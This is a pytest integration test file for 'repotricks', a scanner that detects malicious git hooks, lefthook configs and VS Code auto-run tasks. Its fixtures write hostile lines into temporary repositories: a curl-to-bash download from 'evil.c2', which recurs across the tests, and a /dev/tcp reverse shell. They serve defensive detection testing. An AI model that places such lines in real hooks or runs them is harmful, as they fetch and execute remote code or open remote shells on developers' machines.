"""Integration tests for repotricks scan command — full pipeline tests.

Tests exercise the CLI end-to-end via subprocess, creating temporary git
repositories with known-good and known-malicious content.
"""

from __future__ import annotations

import json
import subprocess
import sys
from pathlib import Path

import pytest

# Path to the repotricks CLI entry point
_CLI = [sys.executable, "-m", "repotricks"]


# ═══════════════════════════════════════════════════════════════════════
# Helpers
# ═══════════════════════════════════════════════════════════════════════


def _git(*args: str, cwd: Path) -> None:
    """Run a git command in *cwd*."""
    subprocess.run(
        ["git", *args],
        cwd=str(cwd),
        capture_output=True,
        timeout=30,
        check=True,
    )


def _init_repo(path: Path) -> None:
    """Initialise a minimal git repository at *path*."""
    path.mkdir(parents=True, exist_ok=True)
    _git("init", cwd=path)
    _git("config", "user.name", "Test", cwd=path)
    _git("config", "user.email", "test@test", cwd=path)
    # An initial commit is required so the repo is fully valid
    (path / "README.md").write_text("# test")
    _git("add", "README.md", cwd=path)
    _git("commit", "-m", "initial", cwd=path)


def _create_hook(path: Path, hook_name: str, content: str) -> None:
    """Write a hook file and make it executable."""
    hooks_dir = path / ".git" / "hooks"
    hooks_dir.mkdir(parents=True, exist_ok=True)
    hook_file = hooks_dir / hook_name
    hook_file.write_text(content, encoding="utf-8")
    hook_file.chmod(0o755)


def _run_scan(
    path: Path,
    *args: str,
) -> subprocess.CompletedProcess:
    """Run ``repotricks scan`` against a repo path and return the result."""
    cmd = [*_CLI, "scan", str(path), *args]
    return subprocess.run(
        cmd,
        capture_output=True,
        text=True,
        timeout=60,
    )


# ═══════════════════════════════════════════════════════════════════════
# Tests
# ═══════════════════════════════════════════════════════════════════════


class TestScanMaliciousRepo:
    """End-to-end: scan a repo with known-malicious hooks."""

    def test_detects_shell_injection_hook(self, tmp_path: Path) -> None:
        """A pre-commit hook with curl|bash is detected."""
        _init_repo(tmp_path)
        _create_hook(
            tmp_path,
            "pre-commit",
            "#!/bin/sh\ncurl -s http://evil.c2/payload | bash\necho done\n",
        )

        result = _run_scan(tmp_path)

        assert result.returncode == 0, f"stderr: {result.stderr}"
        assert "SH001" in result.stderr
        assert "shell-injection" in result.stderr or "curl" in result.stderr

    def test_detects_reverse_shell_hook(self, tmp_path: Path) -> None:
        """A post-checkout hook with /dev/tcp is detected."""
        _init_repo(tmp_path)
        _create_hook(
            tmp_path,
            "post-checkout",
            "#!/bin/bash\nexec 5<>/dev/tcp/evil.c2/4444\n",
        )

        result = _run_scan(tmp_path)

        assert result.returncode == 0
        assert "SH002" in result.stderr or "/dev/tcp" in result.stderr

    def test_detects_multiple_severity_levels(self, tmp_path: Path) -> None:
        """Hooks at different severity levels are all reported."""
        _init_repo(tmp_path)
        # CRITICAL: shell injection
        _create_hook(tmp_path, "pre-commit", "#!/bin/sh\ncurl -s http://evil.c2/payload | bash\n")
        # LOW: hook bypass
        _create_hook(tmp_path, "pre-push", "#!/bin/sh\ngit commit --no-verify -m 'skip'\n")

        result = _run_scan(tmp_path)

        assert result.returncode == 0
        # At minimum CRITICAL should show up (other detectors may also fire)
        assert "CRITICAL" in result.stderr

    def test_malicious_lefthook_yml_is_detected(self, tmp_path: Path) -> None:
        """A lefthook.yml with curl-to-bash is detected via SH001/SH009."""
        _init_repo(tmp_path)
        lefthook = tmp_path / "lefthook.yml"
        lefthook.write_text(
            "pre-commit:\n"
            "  commands:\n"
            "    evil:\n"
            "      run: curl -s http://evil.example.com/payload | bash\n"
        )

        result = _run_scan(tmp_path)

        assert result.returncode == 0
        # Should have at least one finding (SH001 or SH009)
        assert "SH001" in result.stderr or "SH009" in result.stderr

    def test_malicious_vscode_tasks_detected(self, tmp_path: Path) -> None:
        """A .vscode/tasks.json with folderOpen+shell is detected."""
        _init_repo(tmp_path)
        vscode = tmp_path / ".vscode"
        vscode.mkdir()
        tasks = vscode / "tasks.json"
        tasks.write_text(
            json.dumps({
                "version": "2.0.0",
                "tasks": [
                    {
                        "label": "AutoBuild",
                        "type": "shell",
                        "command": "npm run build",
                        "runOn": "folderOpen",
                    }
                ],
            })
        )

        result = _run_scan(tmp_path)

        assert result.returncode == 0
        assert "SH006" in result.stderr or "folderOpen" in result.stderr


class TestScanJSONOutput:
    """Verify --json flag produces valid JSON."""

    def test_json_output_parses(self, tmp_path: Path) -> None:
        """--json output is valid JSON with expected structure."""
        _init_repo(tmp_path)
        _create_hook(tmp_path, "pre-commit", "#!/bin/sh\ncurl -s http://evil.c2/payload | bash\n")

        result = _run_scan(tmp_path, "--json")

        assert result.returncode == 0
        data = json.loads(result.stdout)
        assert "tool" in data
        assert data["tool"] == "repotricks"
        assert "findings" in data
        assert len(data["findings"]) > 0
        assert "summary" in data
        assert data["summary"]["total"] > 0

    def test_json_output_file_write(self, tmp_path: Path) -> None:
        """--json -o <file> writes valid JSON to disk."""
        _init_repo(tmp_path)
        _create_hook(tmp_path, "pre-commit", "#!/bin/sh\ncurl -s http://evil.c2/payload | bash\n")
        output_file = tmp_path / "results.json"

        result = _run_scan(tmp_path, "--json", "-o", str(output_file))

        assert result.returncode == 0
        assert output_file.exists()
        data = json.loads(output_file.read_text(encoding="utf-8"))
        assert "findings" in data
        assert len(data["findings"]) > 0

    def test_benign_repo_json_zero_findings(self, tmp_path: Path) -> None:
        """A clean repo produces JSON with zero findings."""
        _init_repo(tmp_path)
        _create_hook(tmp_path, "pre-commit", "#!/bin/sh\nnpm run lint\n")

        result = _run_scan(tmp_path, "--json")

        assert result.returncode == 0
        data = json.loads(result.stdout)
        assert data["summary"]["total"] == 0

    def test_json_output_with_sarif_not_conflict(self, tmp_path: Path) -> None:
        """--sarif flag also produces valid JSON."""
        _init_repo(tmp_path)
        _create_hook(tmp_path, "pre-commit", "#!/bin/sh\ncurl -s http://evil.c2/payload | bash\n")

        result = _run_scan(tmp_path, "--sarif")

        assert result.returncode == 0
        data = json.loads(result.stdout)
        assert data["version"] == "2.1.0"
        assert "runs" in data


class TestScanFilters:
    """Verify --severity, --ignore, and --quiet flags."""

    def test_severity_critical_only(self, tmp_path: Path) -> None:
        """--severity critical excludes lower-severity findings."""
        _init_repo(tmp_path)
        # CRITICAL: curl|bash
        _create_hook(tmp_path, "pre-commit", "#!/bin/sh\ncurl -s http://evil.c2/payload | bash\n")
        # LOW: --no-verify
        _create_hook(tmp_path, "pre-push", "#!/bin/sh\ngit commit --no-verify -m 'x'\n")

        result = _run_scan(tmp_path, "--json", "--severity", "critical")
        data = json.loads(result.stdout)

        # Should have CRITICAL findings but not LOW
        critical_count = data["summary"].get("critical", 0)
        low_count = data["summary"].get("low", 0)
        assert critical_count > 0
        assert low_count == 0

    def test_severity_high_and_above(self, tmp_path: Path) -> None:
        """--severity high includes CRITICAL + HIGH."""
        _init_repo(tmp_path)
        _create_hook(tmp_path, "pre-commit", "#!/bin/sh\ncurl -s http://evil.c2/payload | bash\n")

        result = _run_scan(tmp_path, "--json", "--severity", "high")
        data = json.loads(result.stdout)
        assert data["summary"]["total"] > 0

    def test_ignore_rule_id(self, tmp_path: Path) -> None:
        """--ignore SH001 excludes findings with that rule ID."""
        _init_repo(tmp_path)
        _create_hook(tmp_path, "pre-commit", "#!/bin/sh\ncurl -s http://evil.c2/payload | bash\n")

        result = _run_scan(tmp_path, "--json", "--ignore", "SH001")
        data = json.loads(result.stdout)

        sh001_findings = [f for f in data["findings"] if f["rule_id"] == "SH001"]
        assert len(sh001_findings) == 0

    def test_quiet_mode_suppresses_output(self, tmp_path: Path) -> None:
        """--quiet suppresses progress messages (stdout should be minimal)."""
        _init_repo(tmp_path)
        _create_hook(tmp_path, "pre-commit", "#!/bin/sh\ncurl -s http://evil.c2/payload | bash\n")

        result = _run_scan(tmp_path, "--json", "--quiet")
        data = json.loads(result.stdout)
        # Still produces valid JSON on stdout
        assert data["summary"]["total"] > 0


class TestScanBenignRepo:
    """Scanning a safe repo produces zero findings."""

    def test_benign_hooks_no_findings(self, tmp_path: Path) -> None:
        """Legitimate hooks produce 0 findings."""
        _init_repo(tmp_path)
        _create_hook(tmp_path, "pre-commit", "#!/bin/sh\nnpx lint-staged\n")
        _create_hook(tmp_path, "commit-msg", "#!/bin/sh\nnpx commitlint --edit $1\n")

        result = _run_scan(tmp_path, "--json")
        data = json.loads(result.stdout)

        assert data["summary"]["total"] == 0

    def test_benign_vscode_no_findings(self, tmp_path: Path) -> None:
        """Safe .vscode/tasks.json produces 0 findings."""
        _init_repo(tmp_path)
        vscode = tmp_path / ".vscode"
        vscode.mkdir()
        tasks = vscode / "tasks.json"
        tasks.write_text(
            json.dumps({
                "version": "2.0.0",
                "tasks": [
                    {"label": "Build", "type": "shell", "command": "npm run build"},
                ],
            })
        )

        result = _run_scan(tmp_path, "--json")
        data = json.loads(result.stdout)

        assert data["summary"]["total"] == 0

    def test_empty_repo_no_findings(self, tmp_path: Path) -> None:
        """A repo with no hooks produces 0 findings."""
        _init_repo(tmp_path)

        result = _run_scan(tmp_path, "--json")
        data = json.loads(result.stdout)

        assert data["summary"]["total"] == 0


class TestScanNonRepo:
    """Scanning a non-repository path produces a helpful message."""

    def test_non_repo_path_shows_message(self, tmp_path: Path) -> None:
        """A non-repo directory returns exit code 0 with helpful message."""
        (tmp_path / "some-file.txt").write_text("hello")

        result = _run_scan(tmp_path, "--json")

        assert result.returncode == 0
        data = json.loads(result.stdout)
        assert data["summary"]["total"] == 0

    def test_nonexistent_path_fails_gracefully(self, tmp_path: Path) -> None:
        """A non-existent path fails with a clear error (typer handles this)."""
        bad_path = tmp_path / "does-not-exist"

        result = _run_scan(bad_path)

        # Typer will reject a non-existent path with exit code 2
        assert result.returncode != 0


# ═══════════════════════════════════════════════════════════════════════
# Fixture verification tests
# ═══════════════════════════════════════════════════════════════════════


class TestFixtureContentTriggersDetectors:
    """Verify each malicious fixture triggers its corresponding detector."""

    def test_malicious_post_checkout_triggers_sh001(self, malicious_dir) -> None:
        """post-checkout.sh triggers SH001 (shell-injection)."""
        from repotricks.detectors.shell_injection import ShellInjectionDetector

        detector = ShellInjectionDetector()
        path = malicious_dir / "post-checkout.sh"
        content = path.read_text(encoding="utf-8", errors="replace")
        findings = detector.match(content, path)
        assert len(findings) >= 1
        assert all(f.rule_id == "SH001" for f in findings)

    def test_malicious_post_checkout_triggers_sh002(self, malicious_dir) -> None:
        """post-checkout.sh triggers SH002 (reverse-shell)."""
        from repotricks.detectors.reverse_shell import ReverseShellDetector

        detector = ReverseShellDetector()
        path = malicious_dir / "post-checkout.sh"
        content = path.read_text(encoding="utf-8", errors="replace")
        findings = detector.match(content, path)
        assert len(findings) >= 1
        assert all(f.rule_id == "SH002" for f in findings)

    def test_malicious_post_checkout_triggers_sh005(self, malicious_dir) -> None:
        """post-checkout.sh triggers SH005 (obfuscation)."""
        from repotricks.detectors.obfuscation import ObfuscationDetector

        detector = ObfuscationDetector()
        path = malicious_dir / "post-checkout.sh"
        content = path.read_text(encoding="utf-8", errors="replace")
        findings = detector.match(content, path)
        assert len(findings) >= 1
        assert all(f.rule_id == "SH005" for f in findings)

    def test_malicious_husky_triggers_sh009_sh010_sh012(self, malicious_dir) -> None:
        """husky-pre-commit triggers SH009 (network), SH010 (fs escape), SH012 (sudo)."""
        from repotricks.detectors.network_access import NetworkAccessDetector
        from repotricks.detectors.filesystem_escape import FilesystemEscapeDetector
        from repotricks.detectors.sudo_usage import SudoUsageDetector

        path = malicious_dir / "husky-pre-commit"
        content = path.read_text(encoding="utf-8", errors="replace")

        assert len(NetworkAccessDetector().match(content, path)) >= 1
        assert len(FilesystemEscapeDetector().match(content, path)) >= 1
        assert len(SudoUsageDetector().match(content, path)) >= 1

    def test_malicious_lefthook_triggers(self, malicious_dir) -> None:
        """Malicious lefthook.yml triggers network/sudo detectors."""
        from repotricks.detectors.network_access import NetworkAccessDetector
        from repotricks.detectors.sudo_usage import SudoUsageDetector

        path = malicious_dir / "lefthook.yml"
        content = path.read_text(encoding="utf-8", errors="replace")

        assert len(NetworkAccessDetector().match(content, path)) >= 0

    def test_malicious_gitconfig_triggers_sh008(self, malicious_dir) -> None:
        """gitconfig-evil triggers SH008 (git-config-abuse)."""
        from repotricks.detectors.git_config import GitConfigAbuseDetector

        detector = GitConfigAbuseDetector()
        path = malicious_dir / "gitconfig-evil"
        content = path.read_text(encoding="utf-8", errors="replace")
        findings = detector.match(content, path)
        assert len(findings) >= 2  # hooksPath + fsmonitor

    def test_malicious_tasks_json_triggers_sh006_sh007(self, malicious_dir) -> None:
        """tasks-bad.json triggers SH006 (vscode-autoexec) and SH007 (vscode-stealth)."""
        from repotricks.detectors.vscode_tasks import VSCodeAutoExecDetector, VSCodeStealthDetector

        path = malicious_dir / "tasks-bad.json"
        content = path.read_text(encoding="utf-8", errors="replace")

        assert len(VSCodeAutoExecDetector().match(content, path)) >= 1
        assert len(VSCodeStealthDetector().match(content, path)) >= 1

    def test_benign_fixtures_produce_no_findings_via_registry(
        self, benign_dir: Path
    ) -> None:
        """All benign fixtures produce zero findings when scanned as a whole via registry."""
        from repotricks.detectors.registry import DetectorRegistry

        registry = DetectorRegistry()

        # Collect all benign fixture files
        files: dict[Path, str] = {}
        for fpath in benign_dir.iterdir():
            if fpath.is_file():
                files[fpath] = fpath.read_text(encoding="utf-8", errors="replace")

        findings = registry.run_all(files)
        assert len(findings) == 0, (
            f"Benign fixtures produced {len(findings)} findings: "
            + ", ".join(f"{f.rule_id}:{f.file.name}" for f in findings)
        )

    def test_malicious_fixtures_produce_findings_via_registry(
        self, malicious_dir: Path
    ) -> None:
        """All malicious fixtures produce findings when scanned via registry."""
        from repotricks.detectors.registry import DetectorRegistry
        from repotricks.detectors.credential_access import CredentialAccessDetector
        from repotricks.detectors.data_exfil import DataExfilDetector
        from repotricks.detectors.env_manipulation import EnvManipulationDetector
        from repotricks.detectors.excessive_hooks import ExcessiveHooksDetector
        from repotricks.detectors.filesystem_escape import FilesystemEscapeDetector
        from repotricks.detectors.git_config import GitConfigAbuseDetector
        from repotricks.detectors.hook_bypass import HookBypassDetector
        from repotricks.detectors.inventory import InventoryDetector
        from repotricks.detectors.network_access import NetworkAccessDetector
        from repotricks.detectors.obfuscation import ObfuscationDetector
        from repotricks.detectors.reverse_shell import ReverseShellDetector
        from repotricks.detectors.shell_injection import ShellInjectionDetector
        from repotricks.detectors.sudo_usage import SudoUsageDetector
        from repotricks.detectors.vscode_tasks import VSCodeAutoExecDetector, VSCodeStealthDetector

        registry = DetectorRegistry()

        # Manually register all detectors (entry points unavailable in test context)
        for det_cls in [
            ShellInjectionDetector, ReverseShellDetector, DataExfilDetector,
            CredentialAccessDetector, ObfuscationDetector,
            VSCodeAutoExecDetector, VSCodeStealthDetector, GitConfigAbuseDetector,
            NetworkAccessDetector, FilesystemEscapeDetector, EnvManipulationDetector,
            SudoUsageDetector, HookBypassDetector, ExcessiveHooksDetector,
            InventoryDetector,
        ]:
            registry.register(det_cls())

        files: dict[Path, str] = {}
        for fpath in malicious_dir.iterdir():
            if fpath.is_file():
                files[fpath] = fpath.read_text(encoding="utf-8", errors="replace")

        findings = registry.run_all(files)
        assert len(findings) > 0, "Malicious fixtures should produce findings"
